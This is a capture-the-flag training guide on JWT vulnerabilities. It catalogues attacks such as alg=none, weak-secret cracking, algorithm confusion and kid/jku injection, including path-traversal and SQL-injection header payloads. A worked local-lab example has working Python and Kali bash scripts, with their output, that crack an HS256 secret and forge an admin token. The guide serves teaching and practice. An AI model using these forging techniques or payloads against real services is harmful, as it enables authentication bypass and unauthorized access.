# JWT Vulnerabilities

> **Category:** Web · Auth / Crypto · **Difficulty:** Intermediate · **Lab demo:** `solves/s27_jwt.py` (verified ✔, PyJWT)
> **Related:** [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md) · [42 Web crypto](../../challenge-types/web-cryptography-mistakes/README.md) · Crypto: HMAC, Digital signatures
> **Practice first:** exercise W27 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** JSON Web Tokens carry claims (`{"role":"user"}`) plus a signature. Bugs in **how the signature is created or verified** let you forge tokens with arbitrary claims.
- **Objective:** Turn `role: user` into `role: admin` (or `sub: guest` into `sub: admin`) with a token the server accepts.
- **Concepts:** JWT structure, HMAC vs RSA/ECDSA signatures, the `alg` header, key management.
- **Why organisers use it:** JWTs are everywhere and have a well-known catalogue of mistakes.
- **Difficulty:** Intermediate (weak secret, alg=none) to Advanced (alg confusion, kid/jku injection).

## Recognition
- **Format:** `eyJhbGciOi….eyJzdWIiOi….signature`: three base64url parts separated by dots. `eyJ` is base64 for `{"`.
- **Where:** `Authorization: Bearer …`, cookies named `token`/`jwt`/`access_token`, localStorage.
- **Descriptions:** "Stateless auth", "We sign our tokens, so they can't be modified", "Only admins can access /admin".

```text
header  {"alg":"HS256","typ":"JWT"}         ← algorithm (attacker-controlled field!)
payload {"sub":"guest","role":"user","iat":…}  ← claims (readable by anyone)
signature = HMAC-SHA256(secret, base64url(header) + "." + base64url(payload))
```

## Prerequisites
- **Essential:** The payload is **encoded, not encrypted**: anyone can read it. Integrity depends entirely on the signature and on the server verifying it correctly.
- **The attack catalogue (try in this order):**

| # | Attack | Condition | Test |
|---|---|---|---|
| 1 | Signature not verified | server decodes without verifying | change payload, keep old sig |
| 2 | `alg: none` | verifier accepts unsigned tokens | header `{"alg":"none"}`, empty signature |
| 3 | Weak HMAC secret | HS256/384/512 with a guessable key | crack offline (wordlist) |
| 4 | Algorithm confusion | server uses `RS256` public key but accepts `HS256` | sign HS256 using the **public key** as HMAC secret |
| 5 | `kid` injection | `kid` used in a file path or SQL | `kid: ../../dev/null` + empty secret; `kid: x' UNION SELECT 'k'-- -` |
| 6 | `jku`/`x5u`/`jwk` injection | server fetches or trusts keys from the header | point to your JWKS / embed your key |
| 7 | Claims logic | no `exp` check, `aud`/`iss` unchecked, role in a different claim | reuse old tokens, edit other claims |

- **Helpful:** Public keys are often published at `/.well-known/jwks.json` or `/jwks.json` (needed for #4).

## Tools
| Tool | Use | Command |
|---|---|---|
| `web/jwt_inspector.py` (toolkit) | decode, crack, forge (HS*/none) | `python3 jwt_inspector.py decode TOKEN` |
| jwt_tool | Full attack suite incl. alg confusion, kid injection | `python3 jwt_tool.py TOKEN -X a` (alg none), `-C -d wordlist` (crack) |
| hashcat | Fast HMAC cracking | `hashcat -m 16500 jwt.txt rockyou.txt` |
| jwt.io | Visual decode (**don't paste real production tokens**) | — |

### Scripts and automation
**`challenges/web/scripts/jwt_inspector.py`** (no dependencies)
- `decode TOKEN`: header, payload, human-readable `iat/nbf/exp`, and warnings (alg none, HMAC crackable, RS→HS confusion candidate, kid/jku/x5u/jwk present, no `exp`).
- `crack TOKEN -w LIST`: tests each word as the HMAC key with a constant-time compare; prints the number of candidates and the time taken.
- `forge TOKEN --set k=v [--set …] (--secret S [--alg HS512] | --none)`: values are parsed as JSON when possible (`--set admin=true` gives a boolean).
- Errors: rejects non-3-part tokens (and explains that 5 parts = JWE), non-HMAC algorithms for cracking, and malformed `--set`.
- Limitation: pure Python (~1M guesses/min). For rockyou-sized lists use `hashcat -m 16500`.

## Solving workflow
1. **Decode** header and payload: `python3 jwt_inspector.py decode TOKEN`. Note `alg`, `kid`, `jku`, and the privilege-bearing claims.
2. **Test verification at all:** modify a claim, keep the old signature, send. *Accepted?* Done.
3. **Test `alg: none`** (and the variants `None`, `NONE`, `nOnE`): `jwt_inspector.py forge TOKEN --set role=admin --none`.
4. **For HS\*:** crack the secret offline. Start with a short common list, then rockyou with hashcat.
5. **For RS\*/ES\*:** get the public key (JWKS endpoint, `/.well-known/`, or derive it from two tokens), then try algorithm confusion.
6. **Header-parameter injections** (`kid`, `jku`, `x5u`, `jwk`) if present.
7. **Forge with the target claims, send, and verify** access to the admin resource.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our JWTs are signed with HS256. Without our secret, you can't become admin."* Target: `POST /jwt/login` → token; `GET /jwt/admin`.

**Vulnerable code** (a dictionary-word secret):
<!-- BEGIN lab-source routes/auth.py:jwt_admin -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.get("/jwt/admin")
def jwt_admin():
    tok = request.headers.get("Authorization", "").removeprefix("Bearer ")
    try:
        claims = jwt.decode(tok, JWT_SECRET, algorithms=["HS256"])
    except jwt.PyJWTError as e:
        return {"error": type(e).__name__}, 401
    if claims.get("role") == "admin":
        return {"flag": FLAGS["27"]}
    return {"error": "admins only", "you": claims}, 403
```
<!-- END lab-source routes/auth.py:jwt_admin -->

**Solve script:**
<!-- BEGIN demo-code s27 -->
_File: `challenges/web/scripts/lab/solves/s27_jwt.py`_

```python
"""27 JWT: inspect, try alg=none, then crack a weak HS256 secret offline and re-sign."""
import base64
import hashlib
import hmac
import json
import requests
from common import BASE, step, show, find_flag, done


def b64url_dec(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64url_enc(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


tok = requests.post(f"{BASE}/jwt/login").json()["token"]
show("token", tok)
h, p, sig = tok.split(".")
step("Decode header and payload (they are only base64url, not encrypted)")
show("header", json.loads(b64url_dec(h)))
show("payload", json.loads(b64url_dec(p)))

claims = json.loads(b64url_dec(p))
claims["role"] = "admin"

step("Attempt 1: alg=none, empty signature")
none_header = b64url_enc(json.dumps({"alg": "none", "typ": "JWT"}).encode())
none_tok = f"{none_header}.{b64url_enc(json.dumps(claims).encode())}."
r = requests.get(f"{BASE}/jwt/admin", headers={"Authorization": f"Bearer {none_tok}"})
show("alg=none", f"{r.status_code} {r.text.strip()}")

step("Attempt 2: crack the HMAC secret offline with a wordlist")
WORDS = ["secret", "password", "123456", "jwt", "changeme", "admin", "letmein", "sunshine", "qwerty"]
signing_input = f"{h}.{p}".encode()
secret = None
for w in WORDS:
    if hmac.compare_digest(b64url_enc(hmac.new(w.encode(), signing_input, hashlib.sha256).digest()), sig):
        secret = w
        break
show("secret", secret)

step("Re-sign the modified payload with the cracked secret")
new_p = b64url_enc(json.dumps(claims, separators=(",", ":")).encode())
new_sig = b64url_enc(hmac.new(secret.encode(), f"{h}.{new_p}".encode(), hashlib.sha256).digest())
forged = f"{h}.{new_p}.{new_sig}"
r = requests.get(f"{BASE}/jwt/admin", headers={"Authorization": f"Bearer {forged}"})
show("forged", f"{r.status_code} {r.text.strip()}")
done(find_flag(r.text))
```
<!-- END demo-code s27 -->

**Actual output:**
<!-- BEGIN demo-output s27 -->
```text
$ python3 solves/s27_jwt.py
token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJndWVzdCIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzk3MDkyNTE1fQ.k05J06PsSraH8iqQw8sVDRlR8INk6V8ziowHGovNHqI
[*] Decode header and payload (they are only base64url, not encrypted)
    header: {'alg': 'HS256', 'typ': 'JWT'}
    payload: {'sub': 'guest', 'role': 'user', 'iat': 1797092515}
[*] Attempt 1: alg=none, empty signature
    alg=none: 401 {"error":"InvalidAlgorithmError"}
[*] Attempt 2: crack the HMAC secret offline with a wordlist
    secret: sunshine
[*] Re-sign the modified payload with the cracked secret
    forged: 200 {"flag":"FLAG{weak_hmac_secret_cracked}"}
[+] FLAG: FLAG{weak_hmac_secret_cracked}
```
<!-- END demo-output s27 -->

**Interpretation:** Decoding shows `HS256` and `role: user`. `alg=none` was **rejected** (`InvalidAlgorithmError`), because PyJWT only accepts the algorithms listed in `algorithms=["HS256"]`, so that path is closed. Cracking the HMAC offline found `sunshine` (a top-rockyou word). Re-signing `role: admin` with it was accepted.

**Why it works:** HMAC security depends entirely on the secret's entropy. A dictionary word can be found offline at millions of guesses per second, with no rate limit because the server is never queried during cracking.

**Same attack with the toolkit** (tested; the forged token was accepted by the lab):
```bash
python3 jwt_inspector.py crack "$TOKEN" -w words.txt
python3 jwt_inspector.py forge "$TOKEN" --set role=admin --secret sunshine
```

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s27 -->
_File: `challenges/web/scripts/lab/solves/s27_jwt.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 27 JWT from a Kali terminal: decode with base64, try alg=none, crack HS256 with hashcat -m 16500, re-sign with openssl.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
b64d() { local s=$(tr -- '-_' '+/' <<<"$1"); while (( ${#s} % 4 )); do s+="="; done; base64 -d <<<"$s"; }
b64u() { base64 -w0 | tr -- '+/' '-_' | tr -d '='; }
tok=$(curl -s -X POST $T/jwt/login | jq -r .token)
IFS=. read -r h p s <<<"$tok"; echo "[*] header $(b64d $h)  payload $(b64d $p)"
claims=$(b64d $p | jq -c '.role="admin"')
none="$(echo -n '{"alg":"none","typ":"JWT"}' | b64u).$(echo -n "$claims" | b64u)."
echo "[*] alg=none -> $(curl -s -H "Authorization: Bearer $none" $T/jwt/admin | head -c 100)"
echo "$tok" > /tmp/wk/jwt.txt
printf '%s\n' secret password 123456 jwt changeme admin letmein sunshine qwerty > /tmp/wk/jwtwords.txt   # use rockyou.txt in practice
hashcat -m 16500 -a 0 /tmp/wk/jwt.txt /tmp/wk/jwtwords.txt --force --quiet --potfile-disable > /tmp/wk/jwt.cracked 2>/dev/null || true
key=$(awk -F: '{print $NF}' /tmp/wk/jwt.cracked); echo "[*] hashcat: secret = $key"
np=$(echo -n "$claims" | b64u)
sig=$(echo -n "$h.$np" | openssl dgst -sha256 -hmac "$key" -binary | b64u)
curl -s -H "Authorization: Bearer $h.$np.$sig" $T/jwt/admin | tee /tmp/wk/w27; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w27 | head -1)"
```
<!-- END demo-kali s27 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s27 -->
```text
$ bash solves/s27_jwt.sh
[*] header {"alg":"HS256","typ":"JWT"}  payload {"sub":"guest","role":"user","iat":1797092567}
[*] alg=none -> {"error":"InvalidAlgorithmError"}
[*] hashcat: secret = sunshine
{"flag":"FLAG{weak_hmac_secret_cracked}"}

[+] FLAG: FLAG{weak_hmac_secret_cracked}
```
<!-- END demo-kali-output s27 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Base64 vs base64url:** JWT uses `-`/`_` and no padding. Standard base64 tools corrupt it.
- **JSON whitespace changes the signature:** sign exactly the bytes you send (the forge command signs its own serialisation consistently).
- **Forgetting `exp`:** a forged token copied from an old one may already be expired. Update `exp`/`iat`.
- **alg=none rejected:** try the case variants, and also keep a dummy signature (`header.payload.x`). Some libraries only check that it's non-empty.
- **Dead end:** strong random secret (cracking fails on rockyou + rules), RS256 strictly enforced, no header injection points. Look for key leaks (`.env`, source) instead.

### Advanced techniques and variations
- **RS256 → HS256 confusion:** `jwt_tool TOKEN -X k -pk public.pem`. Exact PEM formatting (newlines) matters.
- **Recover the RSA public key from two tokens** (`rsa_sign2n` / `jwt_forgery.py`) when no JWKS is exposed.
- **`kid` path traversal:** `"kid": "../../../../dev/null"` and sign with an empty secret (the file content is empty).
- **`jku` → your JWKS** (host `{"keys":[…your public key…]}`); combine with an open redirect on the allowed domain.
- **Psychic signatures (CVE-2022-21449, Java 15–18 ECDSA):** signature `r=s=0` accepted.

## Quick reference
| | |
|---|---|
| **Recognise** | `eyJ….eyJ….sig` in Authorization or cookies |
| **First 3 actions** | `jwt_inspector.py decode` · edit claim + keep sig · `forge --none` |
| **Tools** | jwt_inspector.py, jwt_tool, hashcat -m 16500 |
| **Key commands** | `jwt_inspector.py crack T -w rockyou.txt` · `jwt_inspector.py forge T --set role=admin --secret S` |
| **Next steps** | RS* → JWKS + alg confusion · kid/jku → injection |
| **Pitfalls** | base64url, expired exp, whitespace, wrong alg variant |
